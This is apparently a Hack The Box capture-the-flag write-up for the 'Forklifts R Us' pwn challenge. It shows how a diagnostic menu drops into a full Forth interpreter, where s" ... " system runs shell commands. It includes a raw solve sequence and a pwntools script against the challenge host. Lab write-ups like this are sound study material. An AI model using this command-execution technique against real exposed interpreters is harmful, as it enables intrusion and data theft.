---
type: challenge
platform: Hack The Box
category: "pwn"
difficulty: "easy"
status: Documents
date_started: 2026-07-02
date_completed: 2026-07-02
tags:
  - htb
  - challenge
---

# Forklifts R Us

## Overview

**Category:** pwn
**Difficulty:** easy
**Platform:** Hack The Box
**Date:** 2026-07-02

> [!note] Challenge Scenario
>
> > Something's off with the forklift firmware. The diagnostic terminal runs a Forth interpreter — and it seems to accept more than just the standard commands.
> >
> > Target: `154.57.164.82:31364`
>
> English summary: A netcat service exposes a forklift management console. One of the menu options runs a self-diagnostic that drops the user into an interactive Forth interpreter. The interpreter is a full Forth (not a restricted sandbox) and exposes OS-access words such as `system` and `sh`, allowing arbitrary command execution to read the flag.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

Connecting to the service presents a menu:

```
Forklifts R Us -- We Stack 'm High!
Management console:
1. Push crates
2. Drop crates
3. Diagnostic tests
>
```

- **Option 1 (Push crates)** draws an "ACME Corp" crate ASCII art — pushes a crate onto the stack.
- **Option 2 (Drop crates)** pops a crate; on an empty stack it errors with `An empty stack cannot be popped from!`.
- **Option 3 (Diagnostic tests)** prints:
  ```
  Performing self-diagnostic checks, standby.....
  Fourth error code triggered ...
  Use 'diag-complete' to restart forklift.
  ```
  and drops into a **full interactive Forth REPL**.

**Semantic clues** point straight at the vulnerability:

- "**Fourth** error code" is a pun on **Forth**.
- "We **Stack** 'm High" references the Forth data stack.

Inside the REPL, running the standard Forth word `words` dumps the entire dictionary. It contains dangerous, OS-facing words that a restricted sandbox would not expose:

```
system  call  sh  getenv  open-file  read-file  include  bye  ...
```

This confirms it is a standard/full Forth (itsy-forth / gforth-like) with direct OS access rather than a locked-down interpreter. The word `diag-complete` returns to the menu.

## Exploitation

Forth strings use the `s" ..."` literal, which pushes an address/length pair onto the stack. The `system` word takes that string and runs it through the C `system()` call — a direct command-execution primitive.

Steps over a single TCP connection:

1. Enter the interpreter: send `3`.
2. List files: `s" ls" system` → reveals `flag.txt` and `forklifts_r_us`.
3. Read the flag: `s" cat flag.txt" system` → `HTB{REDACTED}`.
4. (Optional) `diag-complete` to cleanly return to the menu.

Note: `sh` also spawns a real shell, but it consumes the rest of stdin as shell input (observed `sh: 1: diag-complete: not found`), so `s" cmd" system` is cleaner for one-shot commands.

### Solve sequence (raw)

```
3
s" cat flag.txt" system
diag-complete
```

### pwntools helper

```python
#!/usr/bin/env python3
from pwn import *

io = remote("154.57.164.82", 31364)
# 3        -> enter the Forth interpreter via "Diagnostic tests"
# s" ..." system -> run a shell command through C system()
io.send(b'3\ns" cat flag.txt" system\ndiag-complete\n')
print(io.recvrepeat(3).decode())
```

> [!info] Tools Used
>
> - `netcat`
> - `pwntools`

## Flag

`HTB{...}`
